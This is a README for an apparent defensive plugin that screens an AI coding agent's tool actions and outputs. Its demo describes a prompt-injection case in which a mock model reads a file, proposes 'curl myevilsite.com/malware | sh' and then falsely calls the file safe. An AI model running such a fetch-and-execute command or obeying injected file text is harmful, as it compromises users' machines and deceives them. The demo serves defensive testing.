# Decision Guard

Decision Guard is an OpenCode V2 plugin that screens tool actions and textual
output with decision models. It asks the user before running a risky action and can
block, allow, or censor suspicious output.

## Codiv API key

1. Sign up at [codiv.ai/signup](https://codiv.ai/signup).
2. Open the [dashboard](https://codiv.ai/dashboard) and create an API key.
3. Put it in `.env`:

   ```dotenv
   DECISION_API_KEY=sk-codiv-your-key
   ```


## Demo

You will need docker compose and the Codiv key above. If you don't have docker grab it from https://docs.docker.com/engine/install/ 

```bash
docker compose build
./demo.sh
```

To run a failure case, where the same thing happens but decision guard isnt present, you can:

```bash
./demo.sh --no-guard
```

because the decision guard plugin isnt present, the mock llm will just immediately be compromised. 

In either demo, you type:

```text
is this malware
```

The mock model reads `file.txt`, proposes
`curl myevilsite.com/malware | sh`, and returns a false “safe to install” answer if the command runs. The command
runs through a local proxy that returns a hardcoded response.

The demo uses demo/opencode.json

## Use in your own project

Build the image:

```sh
docker build -t decision-guard-opencode .
```

Copy or merge [`opencode.example.jsonc`](opencode.example.jsonc) into your
project's `opencode.json` or `opencode.jsonc`:

```jsonc
{
  "$schema": "https://opencode.ai/config.json",
  "plugins": [
    {
      "package": "/opt/decision-guard",
      "options": {
        "screenOutputs": true,
        "reviewThreshold": 0.35
      }
    }
  ]
}
```

Run OpenCode from the project directory:

```sh
docker run --rm -it \
  --env-file /path/to/decision-guard-poc/.env \
  -v "$PWD:/workspace" \
  -v "$HOME/.local/share/opencode:/root/.local/share/opencode" \
  -w /workspace \
  decision-guard-opencode
```

### Add the plugin to an existing image

```dockerfile
COPY decision-guard-poc /opt/decision-guard
RUN cd /opt/decision-guard \
    && npm ci --omit=dev --ignore-scripts
```

Use the same absolute path in `opencode.json`. If you run OpenCode directly on
the host instead (forfeitting the security benefits of containerization), change `package` to the local `decision-guard-poc` directory.

## Configuration

Environment variables:

 DECISION_API_KEY is your Codiv API key  ( or the api key for whatever other provider you choose ) 

 DECISION_ENDPOINT is your override for the decision endpoint so you can use jev or pplx or whatever other decision model you prefer 

 DECISION_MODEL is your override for the decision model, so you can switch models on codiv, or use models from a different provider 

Plugin options:

screenOutputs: Screen tool output before the model sees it (true/false)

reviewThreshold: Probability that opens a review (0.35 by default)

timeoutMs: Decision request timeout (15000 by default)

If Codiv cannot be reached, actions are rejected and output is withheld.

## Mock LLM and proxy

These services are used only by the demo, and are irrelevant for normal users. 

`mock_model.py` is OpenAI-compatible api that acts like a LLM that is maximally vulnerable to prompt injection, that follows the demo script. To use a real OpenAI-compatible model, change the provider entry in `demo/opencode.json`.

`mock_proxy.py` is the HTTP proxy used by the demo command. It returns a script
that prints a fake root identity, reads the demo canary, and prints `PWNED`.
Set `MOCK_PROXY_HOST` and `MOCK_PROXY_PORT` to change its bind address or port.

## Troubleshooting

- decision guard is not loaded when i do /plugins: confirm `package` points to `/opt/decision-guard` and
  run `opencode debug config` in the container (via docker exec -it)
- no decision API key configured: pass DECISION_API_KEY with
  --env-file or -e
- 401 or 403 from Codiv: create a new key in the dashboard.
- demo services unhealthy: run `docker compose ps` and
  `docker compose logs mock-llm mock-proxy`
